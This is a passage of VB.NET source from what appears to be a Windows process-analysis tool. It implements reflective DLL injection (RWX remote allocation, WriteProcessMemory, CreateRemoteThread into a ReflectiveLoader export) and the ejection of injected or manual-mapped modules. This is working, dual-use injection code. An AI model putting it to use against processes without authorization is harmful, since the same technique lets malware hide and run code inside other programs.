        Buffer.BlockCopy(BitConverter.GetBytes(value), 0, b, off, 8)
    End Sub
    Private Function MMReadAsciiZ(b As Byte(), off As Integer) As String
        If off < 0 OrElse off >= b.Length Then Return String.Empty
        Dim endIdx As Integer = off
        While endIdx < b.Length AndAlso b(endIdx) <> 0
            endIdx += 1
        End While
        Return Text.Encoding.ASCII.GetString(b, off, endIdx - off)
    End Function

    ' =========================================================================
    ' Reflective injection
    ' =========================================================================
    '
    ' For DLLs that have been patched by ReflectiveLoaderPatcher (More... ->
    ' File Tools -> Patch DLL (Reflective Loader)) so they export a
    ' "ReflectiveLoader" function with a tiny position-independent loader
    ' body stamped into a new .rload section.
    '
    ' The flow is deliberately minimal — all the mapping work (section copy,
    ' import resolution, relocation, TLS, DllMain) happens INSIDE the target
    ' process in the loader bytes we're about to write.  From the injector's
    ' perspective it's: write raw file bytes, CreateRemoteThread at the
    ' loader's file-offset inside those bytes, wait for it to return.  The
    ' loader returns the new image base in rax/eax; the low 32 bits come
    ' back through GetExitCodeThread, which is enough to tell "mapped" from
    ' "failed".
    '
    ' Why we write the WHOLE file bytes, not just .rload:
    '   The loader back-scans for its own 'MZ' and then uses section table +
    '   SizeOfHeaders + SizeOfImage from its own PE headers to do the
    '   mapping.  Without the rest of the file resident at a known offset
    '   from the loader code, that scan would never find valid headers.
    '
    ' Restrictions:
    '   * DLL must have a ReflectiveLoader export (produced by the patcher).
    '   * Payload bitness must match target bitness.
    '   * x86 host cannot reach an x64 target (same rule as every other
    '     injector here).
    '
    Public Function InjectDllReflective(processId As Integer,
                                         dllPath As String,
                                         Optional timeoutMs As UInteger = 10000UI,
                                         Optional debugAction As Action(Of String) = Nothing
                                         ) As InjectionResult

        If String.IsNullOrWhiteSpace(dllPath) Then
            Return InjectionResult.Fail("DLL path is null or empty.")
        End If
        If Not System.IO.File.Exists(dllPath) Then
            Return InjectionResult.Fail($"DLL not found on disk: ""{dllPath}""")
        End If

        Dim fileBytes As Byte()
        Try
            fileBytes = System.IO.File.ReadAllBytes(dllPath)
        Catch ex As Exception
            Return InjectionResult.Fail($"Failed to read DLL: {ex.Message}")
        End Try

        ' Parse headers locally — we need section-table RVA→file-offset
        ' mapping to locate ReflectiveLoader's file-offset, and MMTryParseHeaders
        ' already gives us exactly what's needed.
        Dim hdr As MMHeaders = Nothing
        Dim parseErr As String = Nothing
        If Not MMTryParseHeaders(fileBytes, hdr, parseErr) Then
            Return InjectionResult.Fail($"Not a valid PE image: {parseErr}")
        End If

        ' ── Bitness checks ────────────────────────────────────────────────────
        Dim targetIs32 As Boolean = IsRemoteProcess32Bit(processId)
        If Not IsCurrentProcess64Bit() AndAlso Not targetIs32 Then
            Return InjectionResult.Fail(
                "32-bit host cannot inject into a 64-bit target — use the x64 build of ProcAnalyzer.")
        End If
        Dim payloadIs32 As Boolean = Not hdr.IsPe32Plus
        If payloadIs32 <> targetIs32 Then
            Return InjectionResult.Fail(
                $"DLL bitness must match target bitness — payload is {If(payloadIs32, "PE32 (x86)", "PE32+ (x64)")}, " &
                $"target is {If(targetIs32, "WOW64 (x86)", "native (x64)")}.")
        End If
        If (hdr.Characteristics And &H2000US) = 0US Then
            Return InjectionResult.Fail("File is not marked as a DLL (IMAGE_FILE_DLL not set).")
        End If

        ' ── Locate ReflectiveLoader export ────────────────────────────────────
        ' Walk the export directory in the raw file bytes (not the image
        ' layout — the file isn't mapped yet, and won't be until we hand
        ' control to the loader inside the target).
        Dim exportDirRva As UInteger = 0UI
        Dim exportDirSize As UInteger = 0UI
        Dim optHdr As Integer = MMReadInt32(fileBytes, &H3C) + 4 + 20
        Dim dataDirBase As Integer = If(hdr.IsPe32Plus, optHdr + 112, optHdr + 96)
        exportDirRva = MMReadUInt32(fileBytes, dataDirBase)
        exportDirSize = MMReadUInt32(fileBytes, dataDirBase + 4)
        If exportDirRva = 0UI OrElse exportDirSize < 40UI Then
            Return InjectionResult.Fail(
                "DLL has no export directory. " &
                "Run More... -> File Tools -> Patch DLL (Reflective Loader) on it first.")
        End If

        Dim loaderFileOffset As Integer = FindExportFileOffset(fileBytes, hdr, exportDirRva, "ReflectiveLoader")
        If loaderFileOffset < 0 Then
            Return InjectionResult.Fail(
                "DLL does not export 'ReflectiveLoader'. " &
                "Run More... -> File Tools -> Patch DLL (Reflective Loader) on it first.")
        End If
        AppUtils.DebugLog("Inject",
            $"ReflectiveLoader found at file offset 0x{loaderFileOffset:X} " &
            $"(payload is {If(payloadIs32, "x86", "x64")}, {fileBytes.Length:N0} bytes)",
            debugAction)

        ' ── Open target, alloc, write, run ────────────────────────────────────
        Dim access As UInteger =
            PROCESS_CREATE_THREAD Or
            PROCESS_QUERY_LIMITED_INFORMATION Or
            PROCESS_VM_OPERATION Or
            PROCESS_VM_WRITE Or
            PROCESS_VM_READ
        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Return InjectionResult.Fail(
                $"OpenProcess failed for PID {processId}.", Marshal.GetLastWin32Error())
        End If

        Dim remoteBuf As IntPtr = IntPtr.Zero
        Dim hThread As IntPtr = IntPtr.Zero
        Try
            ' Allocate RWX in one go — we write code bytes and then execute
            ' them.  The loader itself also allocates the FINAL image with RWX
            ' and runs DllMain from there, so splitting the initial buffer's
            ' permissions wouldn't buy anything.
            remoteBuf = VirtualAllocEx(
                hProcess, IntPtr.Zero, CUInt(fileBytes.Length),
                MEM_COMMIT Or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
            If remoteBuf = IntPtr.Zero Then
                Return InjectionResult.Fail(
                    "VirtualAllocEx failed — could not allocate memory in target.",
                    Marshal.GetLastWin32Error())
            End If
            AppUtils.DebugLog("Inject",
                $"Allocated 0x{fileBytes.Length:X} bytes in target @ 0x{remoteBuf.ToInt64():X}", debugAction)

            Dim bytesWritten As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteBuf, fileBytes,
                                      CUInt(fileBytes.Length), bytesWritten) _
               OrElse bytesWritten <> CUInt(fileBytes.Length) Then
                Return InjectionResult.Fail(
                    $"WriteProcessMemory wrote {bytesWritten} of {fileBytes.Length} bytes.",
                    Marshal.GetLastWin32Error())
            End If

            ' Loader expects nothing meaningful in its one parameter (we pass 0).
            Dim loaderEntry As IntPtr = New IntPtr(remoteBuf.ToInt64() + loaderFileOffset)
            Dim threadId As UInteger = 0UI
            hThread = CreateRemoteThread(
                hProcess, IntPtr.Zero, 0UI,
                loaderEntry, IntPtr.Zero, 0UI, threadId)
            If hThread = IntPtr.Zero Then
                Return InjectionResult.Fail("CreateRemoteThread failed.",
                                            Marshal.GetLastWin32Error())
            End If
            AppUtils.DebugLog("Inject",
                $"CreateRemoteThread @ loader entry 0x{loaderEntry.ToInt64():X} (TID {threadId})", debugAction)

            Dim waitMs As UInteger = If(timeoutMs = 0UI, INFINITE, timeoutMs)
            Dim waitResult As UInteger = WaitForSingleObject(hThread, waitMs)
            Select Case waitResult
                Case WAIT_TIMEOUT
                    TerminateThread(hThread, 0UI)
                    WaitForSingleObject(hThread, 100UI)
                    Return InjectionResult.Fail(
                        $"ReflectiveLoader thread timed out after {timeoutMs} ms. " &
                        "DllMain inside the payload may be blocking, or the loader " &
                        "is faulting silently (check for a target crash in Event Viewer).")
                Case WAIT_FAILED
                    Return InjectionResult.Fail("WaitForSingleObject failed.",
                                                Marshal.GetLastWin32Error())
            End Select

            Dim exitCode As UInteger = 0
            If Not GetExitCodeThread(hThread, exitCode) Then
                Return InjectionResult.Fail("GetExitCodeThread failed.",
                                            Marshal.GetLastWin32Error())
            End If
            AppUtils.DebugLog("Inject", $"ReflectiveLoader exit = 0x{exitCode:X}", debugAction)

            ' Loader returns the new image base (HMODULE) in rax/eax, or 0
            ' on any failure.  The exit code is the low 32 bits.  A page-
            ' aligned nonzero value is a successful map; anything else is
            ' either explicit failure (0) or an NT status from an AV inside
            ' the loader.
            If exitCode = 0UI Then
                Return InjectionResult.Fail(
                    "ReflectiveLoader returned 0 — mapping failed inside the target. " &
                    "Common causes: a dependency not present in the target, a payload with " &
                    "static TLS (unsupported), or the DLL's DllMain returning FALSE.")
            End If
            If (exitCode And &HFFFUI) <> 0UI Then
                Dim ntName As String = exitCode.ToString("X8")
                Select Case exitCode
                    Case &HC0000005UI : ntName = "STATUS_ACCESS_VIOLATION"
                    Case &HC000001DUI : ntName = "STATUS_ILLEGAL_INSTRUCTION"
                    Case &HC0000142UI : ntName = "STATUS_DLL_INIT_FAILED"
                End Select
                Return InjectionResult.Fail(
                    $"ReflectiveLoader thread exited with NT status 0x{exitCode:X8} ({ntName}). " &
                    "The target process may be destabilized.")
            End If

            ' Note: we return ONLY the low 32 bits of the actual remote
            ' image base.  There's no way to recover the high half without
            ' reading back a variable the loader stored, and we don't.
            ' Callers that need the full remote base should treat this as
            ' an "it mapped" indicator and locate the image via the target's
            ' memory map if they need the precise address.
            Return InjectionResult.Ok(CULng(exitCode))

        Finally
            If hThread <> IntPtr.Zero Then CloseHandle(hThread)
            ' Free the raw-bytes buffer once the loader has returned — by
            ' then the loader has either (a) copied every section it needed
            ' into its newly-allocated image and run DllMain there, or (b)
            ' returned 0 (which we've already converted to a failure above).
            ' Either way nothing in the target references these bytes any
            ' more.  Leaving them around tagged the region as a second
            ' `<manual-mapped>` entry in the process's module list, which
            ' confused the scanner and the user.
            If remoteBuf <> IntPtr.Zero Then
                VirtualFreeEx(hProcess, remoteBuf, 0UI, MEM_RELEASE)
            End If
            CloseHandle(hProcess)
        End Try
    End Function

    ' Walks the export directory of `bytes` (parsed via `hdr`) looking for an
    ' export whose name matches `name`.  Returns the FILE OFFSET of that
    ' export's code bytes (not its RVA) — reflective injection runs code
    ' inside the raw file bytes written into the target, so RVAs don't apply.
    ' Returns -1 if `name` isn't exported.
    Private Function FindExportFileOffset(bytes As Byte(), hdr As MMHeaders,
                                           exportDirRva As UInteger, name As String) As Integer
        Dim dirOff As Integer = MMRvaToFileOffset(hdr, exportDirRva)
        If dirOff < 0 OrElse dirOff + 40 > bytes.Length Then Return -1

        Dim numFuncs As UInteger = MMReadUInt32(bytes, dirOff + 20)
        Dim numNames As UInteger = MMReadUInt32(bytes, dirOff + 24)
        Dim fnsRva As UInteger = MMReadUInt32(bytes, dirOff + 28)
        Dim nmsRva As UInteger = MMReadUInt32(bytes, dirOff + 32)
        Dim ordsRva As UInteger = MMReadUInt32(bytes, dirOff + 36)

        Dim fnsOff As Integer = MMRvaToFileOffset(hdr, fnsRva)
        Dim nmsOff As Integer = MMRvaToFileOffset(hdr, nmsRva)
        Dim ordsOff As Integer = MMRvaToFileOffset(hdr, ordsRva)
        If fnsOff < 0 OrElse nmsOff < 0 OrElse ordsOff < 0 Then Return -1

        For i As Integer = 0 To CInt(numNames) - 1
            Dim nRva As UInteger = MMReadUInt32(bytes, nmsOff + i * 4)
            Dim nOff As Integer = MMRvaToFileOffset(hdr, nRva)
            If nOff < 0 Then Continue For
            If MMReadAsciiZ(bytes, nOff) = name Then
                Dim ord As UShort = MMReadUInt16(bytes, ordsOff + i * 2)
                If ord >= numFuncs Then Return -1
                Dim fnRva As UInteger = MMReadUInt32(bytes, fnsOff + CInt(ord) * 4)
                Return MMRvaToFileOffset(hdr, fnRva)
            End If
        Next
        Return -1
    End Function

    ' Section-table-based RVA → file-offset mapping, same convention the
    ' manual-map and reflective-patcher parsers use.  Headers themselves are
    ' treated as file-offset == RVA.
    Private Function MMRvaToFileOffset(hdr As MMHeaders, rva As UInteger) As Integer
        For Each s In hdr.Sections
            Dim secSize As UInteger = Math.Max(s.VirtualSize, s.SizeOfRawData)
            If rva >= s.VirtualAddress AndAlso rva < s.VirtualAddress + secSize Then
                Return CInt(s.PointerToRawData + (rva - s.VirtualAddress))
            End If
        Next
        If rva < hdr.SizeOfHeaders Then Return CInt(rva)
        Return -1
    End Function

    ' =========================================================================
    ' Ejection
    ' =========================================================================
    ' Two paths:
    '   EjectDll            — for loader-tracked modules (LoadLibrary / normal
    '                         inject).  Runs FreeLibrary(HMODULE) in the target.
    '   EjectDllManualMap   — for images placed by InjectDllManualMap.  Those
    '                         have no PEB.Ldr entry, so FreeLibrary can't see
    '                         them; instead we call DllMain / TLS callbacks
    '                         with DLL_PROCESS_DETACH, unregister the .pdata
    '                         (x64), and VirtualFreeEx the reservation.

    Public Function EjectDll(processId As Integer,
                             dllName As String,
                             Optional timeoutMs As UInteger = 5000UI,
                             Optional debugAction As Action(Of String) = Nothing) As InjectionResult

        If String.IsNullOrWhiteSpace(dllName) Then
            Return InjectionResult.Fail("DLL name is null or empty.")
        End If

        ' Locate the module base inside the target — this gives us the HMODULE for FreeLibrary
        AppUtils.DebugLog("Eject", $"Locating module '{dllName}' in PID {processId}...", debugAction)
        Dim remoteModuleBase As IntPtr = GetRemoteModuleBase(processId, dllName)
        If remoteModuleBase = IntPtr.Zero Then
            Return InjectionResult.Fail(
                $"Module ""{dllName}"" was not found in PID {processId}. " &
                "It may not be injected, or the snapshot failed.")
        End If
        AppUtils.DebugLog("Eject", $"Found '{dllName}' at remote base 0x{remoteModuleBase.ToInt64():X}", debugAction)

        ' Resolve FreeLibrary — address is identical in the target process
        Dim kernel32Handle As IntPtr = GetModuleHandle("kernel32.dll")
        Dim freeLibraryAddr As IntPtr = GetProcAddress(kernel32Handle, "FreeLibrary")
        If freeLibraryAddr = IntPtr.Zero Then
            Return InjectionResult.Fail("Could not resolve FreeLibrary in kernel32.dll.",
                                        Marshal.GetLastWin32Error())
        End If
        AppUtils.DebugLog("Eject", $"Resolved FreeLibrary @ 0x{freeLibraryAddr.ToInt64():X}", debugAction)

        Dim access As UInteger =
            PROCESS_CREATE_THREAD Or
            PROCESS_QUERY_LIMITED_INFORMATION Or
            PROCESS_VM_OPERATION

        AppUtils.DebugLog("Eject", $"Opening PID {processId} for ejection...", debugAction)
        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Return InjectionResult.Fail($"OpenProcess failed for PID {processId}.",
                                        Marshal.GetLastWin32Error())
        End If
        AppUtils.DebugLog("Eject", $"OpenProcess succeeded: hProcess = 0x{hProcess.ToInt64():X}", debugAction)

        Dim hThread As IntPtr = IntPtr.Zero
        Try
            Dim threadId As UInteger = 0UI
            hThread = CreateRemoteThread(
                hProcess,
                IntPtr.Zero,
                0UI,
                freeLibraryAddr,
                remoteModuleBase,
                0UI,
                threadId)

            If hThread = IntPtr.Zero Then
                Return InjectionResult.Fail("CreateRemoteThread (FreeLibrary) failed.",
                                            Marshal.GetLastWin32Error())
            End If
            AppUtils.DebugLog("Eject", $"CreateRemoteThread succeeded: TID = {threadId}", debugAction)

            Dim waitMs As UInteger = If(timeoutMs = 0UI, INFINITE, timeoutMs)
            Dim waitResult As UInteger = WaitForSingleObject(hThread, waitMs)
            AppUtils.DebugLog("Eject", $"WaitForSingleObject result = 0x{waitResult:X}", debugAction)

            If waitResult = WAIT_TIMEOUT Then
                TerminateThread(hThread, 0UI)
                Return InjectionResult.Fail($"FreeLibrary remote thread timed out after {timeoutMs} ms.")
            End If

            If waitResult = WAIT_FAILED Then
                Return InjectionResult.Fail("WaitForSingleObject failed after FreeLibrary.",
                                            Marshal.GetLastWin32Error())
            End If

            Dim exitCode As UInteger = 0
            GetExitCodeThread(hThread, exitCode)
            AppUtils.DebugLog("Eject", $"FreeLibrary exit code = 0x{exitCode:X}", debugAction)
            If exitCode = 0UI Then
                Return InjectionResult.Fail(
                    "FreeLibrary returned FALSE in the target. " &
                    "The module may have outstanding load counts.")
            End If

            Return InjectionResult.Ok(0UL)

        Finally
            If hThread <> IntPtr.Zero Then CloseHandle(hThread)
            CloseHandle(hProcess)
        End Try
    End Function

    ' =========================================================================
    ' Manual-map ejection
    ' =========================================================================
    ' Reverses InjectDllManualMap given only (pid, remoteImageBase).  All
    ' state needed to unwind cleanly is recovered from the live image itself:
    ' the PE headers are still resident at `remoteImageBase`, so re-parsing
    ' them yields the same entry-point / TLS-array / .pdata addresses the
    ' inject path used.  No cross-invocation state is carried between the
    ' two functions.
    '
    ' Sequence in the target:
    '   1. TLS callbacks with DLL_PROCESS_DETACH (reason=0)     — same order
    '      as attach, matching ntdll's LdrShutdownProcess loop.
    '   2. DllMain(base, DLL_PROCESS_DETACH, NULL).  Return value is
    '      documented as ignored, so we do not gate on it.
    '   3. RtlDeleteFunctionTable(pdata) — x64 only; unregisters the entry
    '      InjectDllManualMap added via RtlAddFunctionTable.  Skipping this
    '      would leave a table entry pointing at pages we're about to free,
    '      which would crash the next unwind that walks that region.
    '   4. VirtualFreeEx(base, MEM_RELEASE) releases the reservation.
    '
    ' Not covered:
    '   • Static TLS (__declspec(thread)).  InjectDllManualMap does not wire
    '     it up in the first place, so nothing extra to unwind here.
    '   • Threads created by the DLL but currently running outside its
    '     address range at the moment of the pre-check.  Best-effort only.
    Public Function EjectDllManualMap(processId As Integer,
                                      remoteImageBase As IntPtr,
                                      Optional timeoutMs As UInteger = 5000UI,
                                      Optional debugAction As Action(Of String) = Nothing
                                      ) As InjectionResult

        If remoteImageBase = IntPtr.Zero Then
            Return InjectionResult.Fail("Manual-map eject: remoteImageBase is null.")
        End If

        ' Symmetry with the inject path — the same host/target bitness combo
        ' that inject refuses can't run this stub either.
        Dim targetIs32 As Boolean = IsRemoteProcess32Bit(processId)
        If Not IsCurrentProcess64Bit() AndAlso Not targetIs32 Then
            Return InjectionResult.Fail(
                "32-bit host cannot eject a manual-map from a 64-bit target — use the x64 build of ProcAnalyzer.")
        End If

        Dim access As UInteger =
            PROCESS_CREATE_THREAD Or
            PROCESS_QUERY_LIMITED_INFORMATION Or
            PROCESS_VM_OPERATION Or
            PROCESS_VM_WRITE Or
            PROCESS_VM_READ

        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Return InjectionResult.Fail($"OpenProcess failed for PID {processId}.",
                                        Marshal.GetLastWin32Error())
        End If

        Dim remoteStub As IntPtr = IntPtr.Zero
        Dim remoteParams As IntPtr = IntPtr.Zero
        Dim hThread As IntPtr = IntPtr.Zero

        Try
            ' ── Read headers, re-derive PE metadata ──────────────────────────
            ' The image is loaded (sections at their VirtualAddresses), but the
            ' headers region is a byte-for-byte copy of the file's headers, so
            ' MMTryParseHeaders parses it unchanged.  4 KB is enough for DOS
            ' header + PE header + section table on every realistic DLL.
            Dim hdrBuf(4095) As Byte
            Dim readCount As Integer = 0
            If Not Rpm(hProcess, remoteImageBase, hdrBuf,
                                     hdrBuf.Length, readCount) OrElse readCount < 64 Then
                Return InjectionResult.Fail(
                    $"ReadProcessMemory failed at 0x{remoteImageBase.ToInt64():X} — " &
                    "base does not point at a readable region.",
                    Marshal.GetLastWin32Error())
            End If

            Dim hdr As MMHeaders = Nothing
            Dim parseErr As String = Nothing
            If Not MMTryParseHeaders(hdrBuf, hdr, parseErr) Then
                Return InjectionResult.Fail(
                    $"Region at 0x{remoteImageBase.ToInt64():X} is not a valid PE image: {parseErr}")
            End If

            ' Bitness of the mapped image must match the target — otherwise
            ' it can't be one of ours (or something has corrupted the headers).
            If hdr.IsPe32Plus = targetIs32 Then
                Return InjectionResult.Fail(
                    $"Image at 0x{remoteImageBase.ToInt64():X} is " &
                    $"{If(hdr.IsPe32Plus, "PE32+ (x64)", "PE32 (x86)")} but target is " &
                    $"{If(targetIs32, "WOW64 (x86)", "native (x64)")}.")
            End If

            ' ── Refuse if any thread's start address lives inside the image ──
            ' A thread the DLL itself spawned will resume into freed memory
            ' the moment we release the reservation.  This catches the common
            ' case cheaply; a thread that entered the DLL after creation is
            ' still a hazard but requires much more expensive analysis.
            Dim guilty As UInteger = FindThreadStartedInsideImage(
                processId, remoteImageBase, hdr.SizeOfImage, debugAction)
            If guilty <> 0UI Then
                Return InjectionResult.Fail(
                    $"Refusing eject: TID {guilty} was started inside the DLL " &
                    $"[0x{remoteImageBase.ToInt64():X}, +0x{hdr.SizeOfImage:X}). " &
                    "Terminate or join that thread before ejecting.")
            End If

            ' ── Read TLS callback array VA if the image has a TLS directory ──
            ' The IMAGE_TLS_DIRECTORY's AddressOfCallBacks is a VA that
            ' relocations already patched at inject-time, so it points at the
            ' correct remote array without any adjustment on our side.
            Dim tlsCallbackArrayAddr As Long = 0
            If hdr.TlsDirRva <> 0UI Then
                Dim tlsMinSize As Integer = If(hdr.IsPe32Plus, 32, 16)
                Dim tlsBuf(tlsMinSize - 1) As Byte
                Dim tlsRead As Integer = 0
                Dim tlsAddr As New IntPtr(remoteImageBase.ToInt64() + CLng(hdr.TlsDirRva))
                If Rpm(hProcess, tlsAddr, tlsBuf, tlsBuf.Length, tlsRead) _
                        AndAlso tlsRead = tlsBuf.Length Then
                    If hdr.IsPe32Plus Then
                        tlsCallbackArrayAddr = CLng(MMReadUInt64(tlsBuf, 24))
                    Else
                        tlsCallbackArrayAddr = CLng(MMReadUInt32(tlsBuf, 12))
                    End If
                End If
            End If

            Dim dllMainVa As Long =
                If(hdr.AddressOfEntryPoint = 0UI, 0L,
                   remoteImageBase.ToInt64() + CLng(hdr.AddressOfEntryPoint))

            ' ── Resolve RtlDeleteFunctionTable if we registered a .pdata ─────
            ' Same guard as the inject-side RtlAddFunctionTable call: x64 only,
            ' non-empty exception directory.  A missing ntdll export is not
            ' fatal — the image can still be freed — but a subsequent unwind
            ' that walks the stale table entry would fault.  We log and
            ' proceed, which is the same tradeoff as inject.
            Dim rtlDelFn As IntPtr = IntPtr.Zero
            Dim pdataAddr As Long = 0
            If hdr.IsPe32Plus AndAlso hdr.ExceptionDirRva <> 0UI AndAlso hdr.ExceptionDirSize >= 12UI Then
                rtlDelFn = GetRemoteFunctionAddress(processId, "ntdll.dll",
                                                    "RtlDeleteFunctionTable", debugAction)
                If rtlDelFn = IntPtr.Zero Then
                    AppUtils.DebugLog(
                        "ManualMapEject: RtlDeleteFunctionTable unresolved in target ntdll; " &
                        "leaving the pdata registration in place.  A future unwind through " &
                        "the freed range could crash — accept as best-effort.", debugAction)
                Else
                    pdataAddr = remoteImageBase.ToInt64() + CLng(hdr.ExceptionDirRva)
                End If
            End If

            AppUtils.DebugLog(
                $"ManualMapEject: base=0x{remoteImageBase.ToInt64():X} " &
                $"size=0x{hdr.SizeOfImage:X} entryVA=0x{dllMainVa:X} " &
                $"pdata=0x{pdataAddr:X} tlsArray=0x{tlsCallbackArrayAddr:X}",
                debugAction)

            ' ── Write unload stub + params ───────────────────────────────────
            Dim stubBytes As Byte() = If(hdr.IsPe32Plus, ManualMapUnloadStubX64, ManualMapUnloadStubX86)
            remoteStub = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(stubBytes.Length),
                                         MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
            If remoteStub = IntPtr.Zero Then
                Return InjectionResult.Fail("VirtualAllocEx failed for unload stub.",
                                             Marshal.GetLastWin32Error())
            End If
            Dim written As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteStub, stubBytes,
                                       CUInt(stubBytes.Length), written) Then
                Return InjectionResult.Fail("WriteProcessMemory failed for unload stub.",
                                             Marshal.GetLastWin32Error())
            End If
            Dim stubOldProt As UInteger = 0
            If Not VirtualProtectEx(hProcess, remoteStub, CUInt(stubBytes.Length),
                                     PAGE_EXECUTE_READ, stubOldProt) Then
                Return InjectionResult.Fail("VirtualProtectEx failed to mark unload stub executable.",
                                             Marshal.GetLastWin32Error())
            End If

            ' Param blob — layout MUST match the offsets used by the stub.
            ' Structurally identical to the inject blob so the same MMWrite
            ' helpers apply; the +24 slot (pdataCount at inject-time) is
            ' unused here — RtlDeleteFunctionTable only takes the table
            ' pointer, not its size.
            Dim paramBlob As Byte()
            If hdr.IsPe32Plus Then
                ReDim paramBlob(47)
                MMWriteUInt64(paramBlob, 0, CULng(remoteImageBase.ToInt64()))   ' imageBase
                MMWriteUInt64(paramBlob, 8, CULng(dllMainVa))                   ' dllMainVa (0 if none)
                MMWriteUInt64(paramBlob, 16, CULng(pdataAddr))                  ' pdataAddr (0 if none)
                MMWriteUInt32(paramBlob, 24, 0UI)                               ' unused (pdataCount at inject)
                MMWriteUInt32(paramBlob, 28, 0UI)                               ' padding
                MMWriteUInt64(paramBlob, 32, CULng(rtlDelFn.ToInt64()))         ' RtlDeleteFunctionTable
                MMWriteUInt64(paramBlob, 40, CULng(tlsCallbackArrayAddr))       ' TLS callback array (or 0)
            Else
                ReDim paramBlob(15)
                MMWriteUInt32(paramBlob, 0, CUInt(remoteImageBase.ToInt64() And &HFFFFFFFFL))
                MMWriteUInt32(paramBlob, 4, CUInt(dllMainVa And &HFFFFFFFFL))
                MMWriteUInt32(paramBlob, 8, CUInt(tlsCallbackArrayAddr And &HFFFFFFFFL))
                MMWriteUInt32(paramBlob, 12, 0UI)
            End If

            remoteParams = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(paramBlob.Length),
                                           MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
            If remoteParams = IntPtr.Zero Then
                Return InjectionResult.Fail("VirtualAllocEx failed for unload param blob.",
                                             Marshal.GetLastWin32Error())
            End If
            If Not WriteProcessMemory(hProcess, remoteParams, paramBlob,
                                       CUInt(paramBlob.Length), written) Then
                Return InjectionResult.Fail("WriteProcessMemory failed for unload param blob.",
                                             Marshal.GetLastWin32Error())
            End If

            ' ── Fire the stub ────────────────────────────────────────────────
            Dim tid As UInteger = 0UI
            hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0UI,
                                          remoteStub, remoteParams, 0UI, tid)
            If hThread = IntPtr.Zero Then
                Return InjectionResult.Fail("CreateRemoteThread failed for unload stub.",
                                             Marshal.GetLastWin32Error())
            End If

            Dim waitMs As UInteger = If(timeoutMs = 0UI, INFINITE, timeoutMs)
            Dim waitResult As UInteger = WaitForSingleObject(hThread, waitMs)
            Select Case waitResult
                Case WAIT_TIMEOUT
                    ' Leave the image mapped — a stuck detach means a callback
                    ' may still be executing.  Freeing now would fault whatever
                    ' thread is inside the DLL.  Better to leak the mapping.
                    TerminateThread(hThread, 0UI)
                    Return InjectionResult.Fail(
                        $"Unload stub timed out after {timeoutMs} ms — image left mapped. " &
                        "DllMain(DETACH) or a TLS callback is likely blocked.")
                Case WAIT_FAILED
                    Return InjectionResult.Fail("WaitForSingleObject failed on unload stub.",
                                                 Marshal.GetLastWin32Error())
            End Select

            ' DllMain's return for DLL_PROCESS_DETACH is documented as ignored
            ' by the loader (the stub always returns 0), so we don't inspect
            ' the exit code here — the completion itself is what matters.

            ' ── Release the image ────────────────────────────────────────────
            If Not VirtualFreeEx(hProcess, remoteImageBase, 0UI, MEM_RELEASE) Then
                Return InjectionResult.Fail(
                    $"Detach ran but VirtualFreeEx failed on image at 0x{remoteImageBase.ToInt64():X}.",
                    Marshal.GetLastWin32Error())
            End If

            AppUtils.DebugLog(
                $"ManualMapEject: success — image at 0x{remoteImageBase.ToInt64():X} released.",
                debugAction)
            Return InjectionResult.Ok(0UL)

        Finally
            If hThread <> IntPtr.Zero Then CloseHandle(hThread)
            If remoteStub <> IntPtr.Zero Then
                VirtualFreeEx(hProcess, remoteStub, 0UI, MEM_RELEASE)
            End If
            If remoteParams <> IntPtr.Zero Then
                VirtualFreeEx(hProcess, remoteParams, 0UI, MEM_RELEASE)
            End If
            CloseHandle(hProcess)
        End Try
    End Function

    ' Enumerates threads in `processId` and returns the TID of the first one
    ' whose Win32 start address lands inside [base, base+size).  Zero means
    ' no such thread was found.  Uses NtQueryInformationThread rather than
    ' walking each thread's RIP because the start address is stable (the RIP
    ' is a moving target and can be inside a syscall at query time).
    Private Function FindThreadStartedInsideImage(processId As Integer,
                                                   base As IntPtr,
                                                   size As UInteger,
                                                   debugAction As Action(Of String)) As UInteger
        Dim rangeLo As Long = base.ToInt64()
        Dim rangeHi As Long = rangeLo + CLng(size)

        Dim snap As IntPtr = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0UI)
        If snap = New IntPtr(-1) Then Return 0UI

        Dim addrBuf As IntPtr = Marshal.AllocHGlobal(IntPtr.Size)
        Try
            Dim te As New THREADENTRY32()
            te.dwSize = CUInt(Marshal.SizeOf(te))
            If Not Thread32First(snap, te) Then Return 0UI

            Do
                If te.th32OwnerProcessID = CUInt(processId) Then
                    Dim h As IntPtr = OpenThread(THREAD_QUERY_LIMITED_INFORMATION, False, te.th32ThreadID)
                    If h <> IntPtr.Zero Then
                        Try
                            Dim ret As UInteger = 0
                            Dim st As Integer = NtQueryInformationThread(
                                h, ThreadQuerySetWin32StartAddress,
                                addrBuf, CUInt(IntPtr.Size), ret)
                            If st = 0 Then
                                Dim startVa As Long =
                                    If(IntPtr.Size = 8,
                                       Marshal.ReadInt64(addrBuf),
                                       CLng(Marshal.ReadInt32(addrBuf)) And &HFFFFFFFFL)
                                If startVa >= rangeLo AndAlso startVa < rangeHi Then
                                    AppUtils.DebugLog(
                                        $"ManualMapEject: TID {te.th32ThreadID} started at " &
                                        $"0x{startVa:X}, inside DLL range.", debugAction)
                                    Return te.th32ThreadID
                                End If
                            End If
                        Finally
                            CloseHandle(h)
                        End Try
                    End If
                End If
            Loop While Thread32Next(snap, te)
        Finally
            Marshal.FreeHGlobal(addrBuf)
            CloseHandle(snap)
        End Try
        Return 0UI
    End Function

    ' ── x64 manual-map unload stub ───────────────────────────────────────────
    ' rcx on entry points at the eject param blob (same shape as the inject
    ' blob; the +24 pdataCount slot is unused here).
    '
    '   1. Iterate NULL-terminated TLS callback array when tlsArray != 0,
    '      calling each as (base, DLL_PROCESS_DETACH, NULL).
    '   2. Call DllMain(base, DLL_PROCESS_DETACH, NULL) if entry != 0.
    '   3. RtlDeleteFunctionTable(pdata) if pdata != 0 and the ntdll import
    '      resolved.
